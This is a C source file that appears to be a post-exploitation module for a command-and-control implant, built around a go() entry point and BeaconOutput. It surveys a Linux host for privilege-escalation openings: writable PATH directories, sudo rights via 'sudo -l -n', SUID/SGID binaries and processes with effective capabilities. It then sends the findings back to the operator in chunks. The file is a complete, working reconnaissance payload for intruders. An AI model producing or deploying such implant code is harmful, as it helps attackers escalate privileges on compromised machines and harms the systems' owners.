#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <sys/stat.h>
#include <stdarg.h>
#include "beacon.h"

#define OUT_SZ 32768

static char*  s_buf;
static size_t s_pos;
static size_t s_cap;

static void pe_append(const char* s) {
    size_t l = strlen(s);
    if (s_pos + l + 1 > s_cap)
        return;
    memcpy(s_buf + s_pos, s, l);
    s_pos += l;
    s_buf[s_pos] = '\0';
}

static void pe_printf(const char* fmt, ...) {
    char tmp[512];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(tmp, sizeof(tmp), fmt, ap);
    va_end(ap);
    pe_append(tmp);
}

static void scan_suid(const char* dir, int depth) {
    if (depth <= 0)
        return;
    DIR* d = opendir(dir);
    if (!d)
        return;
    struct dirent* ent;
    while ((ent = readdir(d)) != NULL) {
        if (ent->d_name[0] == '.')
            continue;
        char path[512];
        snprintf(path, sizeof(path), "%s/%s", dir, ent->d_name);
        struct stat st;
        if (lstat(path, &st) != 0)
            continue;
        if (S_ISDIR(st.st_mode))
            scan_suid(path, depth - 1);
        else if (S_ISREG(st.st_mode) && (st.st_mode & (S_ISUID | S_ISGID)))
            pe_printf("  %s%s %s\n",
                      (st.st_mode & S_ISUID) ? "SUID " : "",
                      (st.st_mode & S_ISGID) ? "SGID" : "",
                      path);
    }
    closedir(d);
}

void go(char* args, int len) {
    (void)args;
    (void)len;

    s_cap = OUT_SZ;
    s_pos = 0;
    s_buf = calloc(1, s_cap);
    if (!s_buf)
        return;

    pe_append("=== Writable PATH directories ===\n");
    const char* path_env = getenv("PATH");
    if (path_env) {
        char* pcopy = strdup(path_env);
        char* tok = strtok(pcopy, ":");
        int found = 0;
        while (tok) {
            if (access(tok, W_OK) == 0) {
                pe_printf("  [WRITABLE] %s\n", tok);
                found = 1;
            }
            tok = strtok(NULL, ":");
        }
        if (!found)
            pe_append("  (none)\n");
        free(pcopy);
    }

    pe_append("\n=== sudo -l ===\n");
    FILE* sf = popen("sudo -l -n 2>&1", "r");
    if (sf) {
        char line[256];
        while (fgets(line, sizeof(line), sf))
            pe_append(line);
        pclose(sf);
    }

    pe_append("\n=== SUID/SGID binaries ===\n");
    const char* scan_dirs[] = {
        "/usr/bin", "/usr/sbin", "/bin", "/sbin",
        "/usr/local/bin", "/usr/local/sbin", "/opt", NULL
    };
    for (int i = 0; scan_dirs[i]; i++)
        scan_suid(scan_dirs[i], 2);

    pe_append("\n=== Processes with capabilities (CapEff != 0) ===\n");
    DIR* proc = opendir("/proc");
    if (proc) {
        struct dirent* dent;
        while ((dent = readdir(proc)) != NULL) {
            int is_pid = 1;
            for (char* p = dent->d_name; *p; p++) {
                if (*p < '0' || *p > '9') {
                    is_pid = 0;
                    break;
                }
            }
            if (!is_pid)
                continue;
            char spath[64];
            snprintf(spath, sizeof(spath), "/proc/%s/status", dent->d_name);
            FILE* stf = fopen(spath, "r");
            if (!stf)
                continue;
            char comm[64] = "?";
            unsigned long cap_eff = 0;
            char line[256];
            while (fgets(line, sizeof(line), stf)) {
                if (strncmp(line, "Name:", 5) == 0)
                    sscanf(line + 5, " %63s", comm);
                else if (strncmp(line, "CapEff:", 7) == 0)
                    sscanf(line + 7, " %lx", &cap_eff);
            }
            fclose(stf);
            if (cap_eff)
                pe_printf("  PID %-6s %-20s CapEff=%016lx\n", dent->d_name, comm, cap_eff);
        }
        closedir(proc);
    }

    size_t off = 0;
    while (off < s_pos) {
        size_t chunk = s_pos - off;
        if (chunk > 3800)
            chunk = 3800;
        BeaconOutput(CALLBACK_OUTPUT, s_buf + off, (int)chunk);
        off += chunk;
    }
    free(s_buf);
    s_buf = NULL;
}